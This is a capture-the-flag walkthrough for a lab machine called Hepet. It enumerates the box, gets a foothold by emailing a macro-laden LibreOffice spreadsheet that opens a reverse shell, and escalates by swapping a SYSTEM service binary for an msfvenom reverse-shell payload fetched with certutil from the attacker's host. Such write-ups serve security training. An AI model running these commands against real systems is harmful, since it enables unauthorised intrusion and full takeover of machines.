# Hepet

## Initial access

Ran `autorecon` to enumerate the target:

```
sudo autorecon 192.168.118.140
```

Open ports discovered:

- **25** — SMTP (Mercury/32 smtpd (Mail server account Maiser))
    - `[25][smtp-enum] host: 192.168.118.140   login: admin`
- **79** — Finger (Mercury/32 fingerd)
    - `Login: Admin         Name: Mail System Administrator`
- **105**
- **106** — pop3pw (Mercury/32 poppass service)
- **110** — POP3
- **135** — MSRPC (Microsoft Windows RPC)
    - `192.168.118.140 is 64-bit`
- **139** — NetBIOS SSN (Microsoft Windows netbios-ssn)
- **143** — IMAP (Mercury/32 imapd 4.62)
- **443** — HTTPS (Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23))
    - Additional webpages:
        - https://192.168.118.140/fonts/
        - https://192.168.118.140/team/
- **445** — SMB
- **2224** — HTTP (Mercury/32 httpd)
    - Additional webpages:
        - http://192.168.118.140:2224/mlss
        - http://192.168.118.140:2224/mail
- **5040**
- **7680**
- **8000** — HTTP (Apache httpd 2.4.46 ((Win64) OpenSSL/1.1.1g PHP/7.3.23))
    - Seems to be the same web pages as port **443**
- **11100** — VNC (VNC (protocol 3.8))
- **20001** — FTP (FileZilla ftpd 0.9.41 beta)
    - Anonymous login allowed
- **33006** — MySQL (MariaDB 10.3.24 or later (unauthorized))
    - `Host '192.168.45.208' is not allowed to connect to this MariaDB server`
- **49664**
- **49666**
- **49665**
- **49667**
- **49668**
- **49669**

The enumeration did not identify a service behind ports **105**, **5040**, **7680** or **49664**–**49669**. The NetBIOS scan on port **139** disclosed the following operating system information:

```
OS: Windows 10, Windows Server 2019, Windows Server 2016
OS version: '10.0'
OS release: '2004'
OS build: '19041'
```

No session could be established against the SMB service during enumeration:

- Could not establish null session: STATUS_ACCESS_DENIED
- Could not establish guest session: STATUS_LOGON_FAILURE

Explored the FTP server on port **20001** — anonymous login is allowed:

```
ftp anonymous@192.168.118.140 -p 20001

ftp> ls -al
229 Entering Extended Passive Mode (|||49851|)
150 Connection accepted
-r--r--r-- 1 ftp ftp            312 Oct 20  2020 .babelrc
-r--r--r-- 1 ftp ftp            147 Oct 20  2020 .editorconfig
-r--r--r-- 1 ftp ftp             23 Oct 20  2020 .eslintignore
-r--r--r-- 1 ftp ftp            779 Oct 20  2020 .eslintrc.js
-r--r--r-- 1 ftp ftp            167 Oct 20  2020 .gitignore
-r--r--r-- 1 ftp ftp            228 Oct 20  2020 .postcssrc.js
-r--r--r-- 1 ftp ftp            346 Oct 20  2020 .tern-project
drwxr-xr-x 1 ftp ftp              0 Oct 20  2020 build
drwxr-xr-x 1 ftp ftp              0 Oct 20  2020 config
-r--r--r-- 1 ftp ftp           1376 Oct 20  2020 index.html
-r--r--r-- 1 ftp ftp         425010 Oct 20  2020 package-lock.json
-r--r--r-- 1 ftp ftp           2454 Oct 20  2020 package.json
-r--r--r-- 1 ftp ftp           1100 Oct 20  2020 README.md
drwxr-xr-x 1 ftp ftp              0 Oct 20  2020 src
drwxr-xr-x 1 ftp ftp              0 Oct 20  2020 static
-r--r--r-- 1 ftp ftp            127 Oct 20  2020 _redirects
```

Recursively downloaded all files and folders from the FTP server:

```
mkdir ftp
wget -r -np -nH --user="anonymous" ftp://192.168.118.140:20001
```

The files retrieved from the FTP server were explored — nothing interesting was found.

Explored `https://192.168.118.140` — the site contains information about the team. Interestingly, Jonas K.'s job title appears out of place: `SicMundusCreatusEst`, which could be a potential password.

Explored `https://192.168.118.140/team/`:

```
[IMG] agnes.jpeg 2020-10-20 16:10 469K
[IMG] charlotte.jpeg 2020-10-20 16:08 448K
[IMG] ela_arwel.jpeg 2020-10-20 16:11 532K
[IMG] jonas.jpeg 2020-10-20 16:09 393K
[IMG] magnus.jpeg 2020-10-20 16:10 475K
[IMG] martha.jpeg 2020-10-20 16:08 424K
```

The team page listed several images, which could be a list of usernames. They were compiled into a list:

```
nano users.txt
agnes
charlotte
ela_arwel
jonas
magnus
martha
```

Enumerated SMTP for valid usernames:

```
smtp-user-enum -M VRFY -U users.txt -t 192.168.118.140
...
192.168.118.140: charlotte exists
192.168.118.140: agnes exists
192.168.118.140: magnus exists
192.168.118.140: jonas exists
192.168.118.140: martha exists
```

Possible credentials: `jonas:SicMundusCreatusEst`.

Tried logging into the FTP server as `jonas`:

```
ftp jonas@192.168.118.140 -p 20001
Password: SicMundusCreatusEst
530 Login or password incorrect!
ftp: Login failed
```

Tried listing the SMB shares as `jonas`:

```
smbclient -L //192.168.118.140/ -U jonas
Password for [WORKGROUP\jonas]:
session setup failed: NT_STATUS_LOGON_FAILURE
```

Tried dumping emails from POP3 as `jonas`:

```
curl -s -u jonas:SicMundusCreatusEst pop3://192.168.118.140/
```

Nothing was found.

Enumerated the mailboxes from IMAP as `jonas`:

```
curl -k -u jonas:SicMundusCreatusEst imap://192.168.118.140/
* LIST (\NoInferiors) "/" INBOX

curl -k -u jonas:SicMundusCreatusEst "imap://192.168.118.140/INBOX;MAILINDEX=1"
Received: from spooler by localhost (Mercury/32 v4.62); 19 Oct 2020 12:28:52 -0700
X-Envelope-To: <jonas@localhost>
Return-path: <mailadmin@localhost>
Received: from kali (192.168.118.8) by localhost (Mercury/32 v4.62) with ESMTP ID MG000008;
   19 Oct 2020 12:28:51 -0700
Message-ID: <841577.174232469-sendEmail@kali>
From: "mailadmin@localhost" <mailadmin@localhost>
To: "jonas@localhost" <jonas@localhost>
Subject: Weak Password
Date: Mon, 19 Oct 2020 19:28:50 +0000
X-Mailer: sendEmail-1.56
MIME-Version: 1.0
Content-Type: multipart/related; boundary="----MIME delimiter for sendEmail-502425.856729136"
X-PMFLAGS: 570949760 0 1 YOM77S9H.CNM

This is a multi-part message in MIME format. To properly display this message you need a MIME-Version 1.0 compliant Email program.

------MIME delimiter for sendEmail-502425.856729136
Content-Type: text/plain;
        charset="iso-8859-1"
Content-Transfer-Encoding: 7bit

Hey Jonas,

Please change your password, you cannot use the same password as your one liner description, just dont.

Thanks!


------MIME delimiter for sendEmail-502425.856729136--

curl -k -u jonas:SicMundusCreatusEst "imap://192.168.118.140/INBOX;MAILINDEX=2"
Received: from spooler by localhost (Mercury/32 v4.62); 19 Oct 2020 12:28:41 -0700
X-Envelope-To: <jonas@localhost>
Return-path: <mailadmin@localhost>
Received: from kali (192.168.118.8) by localhost (Mercury/32 v4.62) with ESMTP ID MG000001;
   19 Oct 2020 12:28:40 -0700
Message-ID: <359094.447081105-sendEmail@kali>
From: "mailadmin@localhost" <mailadmin@localhost>
To: "agnes@localhost" <agnes@localhost>
Cc: "jonas@localhost" <jonas@localhost>,
 "magnus@localhost" <magnus@localhost>
Subject: Important
Date: Mon, 19 Oct 2020 19:28:39 +0000
X-Mailer: sendEmail-1.56
MIME-Version: 1.0
Content-Type: multipart/related; boundary="----MIME delimiter for sendEmail-808784.915440814"

This is a multi-part message in MIME format. To properly display this message you need a MIME-Version 1.0 compliant Email program.

------MIME delimiter for sendEmail-808784.915440814
Content-Type: text/plain;
        charset="iso-8859-1"
Content-Transfer-Encoding: 7bit

Team,

We will be changing our office suite to LibreOffice. For the moment, all the spreadsheets and documents will be first procesed in the mail server directly to check the compatibility.

I will forward all the documents after checking everything is working okay.

Sorry for the inconveniences.


------MIME delimiter for sendEmail-808784.915440814--

curl -k -u jonas:SicMundusCreatusEst "imap://192.168.118.140/INBOX;MAILINDEX=3"
Received: from spooler by localhost (Mercury/32 v4.62); 19 Oct 2020 12:28:52 -0700
X-Envelope-To: <jonas@localhost>
Return-path: <martha@localhost>
Received: from kali (192.168.118.8) by localhost (Mercury/32 v4.62) with ESMTP ID MG000006;
   19 Oct 2020 12:28:48 -0700
Message-ID: <898523.650921078-sendEmail@kali>
From: "martha@localhost" <martha@localhost>
To: "jonas@localhost" <jonas@localhost>
Subject: Love
Date: Mon, 19 Oct 2020 19:28:47 +0000
X-Mailer: sendEmail-1.56
MIME-Version: 1.0
Content-Type: multipart/related; boundary="----MIME delimiter for sendEmail-159605.589303286"

This is a multi-part message in MIME format. To properly display this message you need a MIME-Version 1.0 compliant Email program.

------MIME delimiter for sendEmail-159605.589303286
Content-Type: text/plain;
        charset="iso-8859-1"
Content-Transfer-Encoding: 7bit

Forever and ever?


------MIME delimiter for sendEmail-159605.589303286--

curl -k -u jonas:SicMundusCreatusEst "imap://192.168.118.140/INBOX;MAILINDEX=4"
Received: from spooler by localhost (Mercury/32 v4.62); 19 Oct 2020 12:28:52 -0700
X-Envelope-To: <jonas@localhost>
Return-path: <agnes@localhost>
Received: from kali (192.168.118.8) by localhost (Mercury/32 v4.62) with ESMTP ID MG00000A;
   19 Oct 2020 12:28:54 -0700
Message-ID: <135985.54474035-sendEmail@kali>
From: "agnes@localhost" <agnes@localhost>
To: "mailadmin@localhost" <mailadmin@localhost>
Cc: "jonas@localhost" <jonas@localhost>,
 "magnus@localhost" <magnus@localhost>
Subject: Contacts Information
Date: Mon, 19 Oct 2020 19:28:53 +0000
X-Mailer: sendEmail-1.56
MIME-Version: 1.0
Content-Type: multipart/related; boundary="----MIME delimiter for sendEmail-678721.390272589"

This is a multi-part message in MIME format. To properly display this message you need a MIME-Version 1.0 compliant Email program.

------MIME delimiter for sendEmail-678721.390272589
Content-Type: text/plain;
        charset="iso-8859-1"
Content-Transfer-Encoding: 7bit

Hi team!

I'm new here, will be doing PR for the company.
Its a pleasure to work with all of you!

If you can please send to mailadmin the spreadsheet for printing with all the company contacts will be really apreciated .

Ela, can you install the office suite on my machine?

Cheers!


------MIME delimiter for sendEmail-678721.390272589--
```

The emails revealed the following:

- The one-liner description was confirmed as Jonas's password (email 1).
- The machine is potentially running LibreOffice (email 2) — spreadsheets and documents are processed on the mail server, which could mean these files are parsed and macros could be executed.
- A bitmap image was found in email 5.

Generated a malicious ODS file containing a reverse shell (using the script from https://github.com/0bfxgh0st/MMG-LO):

```
python3 mmg-ods.py windows 192.168.45.208 4444
```

Sent an email to `mailadmin@localhost` containing the malicious ODS file and caught the reverse shell with `penelope`:

```
swaks -t mailadmin@localhost --from jonas@localhost --attach @file.ods --server 192.168.118.140
...

# penelope
PS C:\Program Files\LibreOffice\program> whoami
hepet\ela arwel
```

Retrieved the `local.txt` flag:

```
PS C:\Program Files\LibreOffice\program> cd "C:\Users\ela arwel\Desktop"
PS C:\Users\ela arwel\Desktop> type local.txt
5aa4bfc5e7128cee03aaea83a4120cd4
```

## Privilege escalation

Uploaded `winPEASany.exe` to the target for privilege escalation enumeration and ran it:

```
PS C:\Users\ela arwel\Desktop> certutil -urlcache -split -f http://192.168.45.208:9001/windows/enum/winPEASany.exe

PS C:\Users\ela arwel\Desktop> ./winPEASany.exe
```

Important findings from the winPEAS output:

```
???????????? Home folders found (T1083)
    C:\Users\Administrator : Ela Arwel [Allow: AllAccess]
    C:\Users\All Users
    C:\Users\Default
    C:\Users\Default User
    C:\Users\Ela Arwel : Ela Arwel [Allow: AllAccess]
    C:\Users\Public : Interactive [Allow: WriteData/CreateFiles]

???????????? Looking for AutoLogon credentials (T1552.002)
    Plaintext AutoLogon password found in Winlogon registry values
    AutoAdminLogon                :  1
    DefaultUserName               :  Ela Arwel
    DefaultPassword               :  LadderWheelGallon443

???????????? Interesting Processes -non Microsoft- (T1057)
    mysqld(6692)[c:\xampp\mysql\bin\mysqld.exe] -- POwn: Ela Arwel
    Permissions: Users [Allow: AllAccess], Authenticated Users [Allow: WriteData/CreateFiles]
    Possible DLL Hijacking folder: c:\xampp\mysql\bin (Users [Allow: AllAccess], Authenticated Users [Allow: WriteData/CreateFiles])
    Command Line: "c:\xampp\mysql\bin\mysqld.exe" --defaults-file="c:\xampp\mysql\bin\my.ini" --standalone
   =================================================================================================

    httpd(6684)[c:\xampp\apache\bin\httpd.exe] -- POwn: Ela Arwel
    Permissions: Users [Allow: AllAccess], Authenticated Users [Allow: WriteData/CreateFiles]
    Possible DLL Hijacking folder: c:\xampp\apache\bin (Users [Allow: AllAccess], Authenticated Users [Allow: WriteData/CreateFiles])
    Command Line: c:\xampp\apache\bin\httpd.exe

???????????? Interesting Services -non Microsoft- (T1007)
VeyonService(Veyon Solutions - Veyon Service)[C:\Users\Ela Arwel\Veyon\veyon-service.exe] - Auto - Running - No quotes and Space detected
    File Permissions: Ela Arwel [Allow: AllAccess]
    Possible DLL Hijacking in binary folder: C:\Users\Ela Arwel\Veyon (Ela Arwel [Allow: AllAccess])
```

The `VeyonService` service binary resides in a folder owned by the current user and runs as SYSTEM with automatic startup, so it was hijacked by replacing the service executable with a reverse shell payload. The original binary was backed up and the payload was downloaded over HTTP:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.208 LPORT=4444 EXITFUNC=thread -f exe -o shell.exe

PS C:\Users\ela arwel\Desktop> certutil -urlcache -split -f http://192.168.45.208:9001/shell.exe shell.exe

PS C:\Users\ela arwel\Desktop> move "C:\Users\Ela Arwel\Veyon\veyon-service.exe" "C:\Users\Ela Arwel\Veyon\veyon-service.exe.bak"
PS C:\Users\ela arwel\Desktop> move shell.exe "C:\Users\Ela Arwel\Veyon\veyon-service.exe"
```

Checked the `StartMode` of `VeyonService` to confirm it starts automatically:

```
PS C:\Users\ela arwel\Desktop> Get-CimInstance -ClassName win32_service | Select Name, StartMode | Where-Object {$_.Name -like 'VeyonService'}

Name         StartMode
----         ---------
VeyonService Auto
```

Restarted the machine and caught the reverse shell with `penelope`:

```
PS C:\Users\ela arwel\Desktop> shutdown /r /t 0

# penelope
C:\WINDOWS\system32>whoami
nt authority\system
```

Retrieved the `proof.txt` flag:

```
C:\WINDOWS\system32>cd C:\Users\Administrator\Desktop
C:\Users\Administrator\Desktop>type proof.txt
71fd5fcdedbdf17603fdd7f4a3443bbf
```
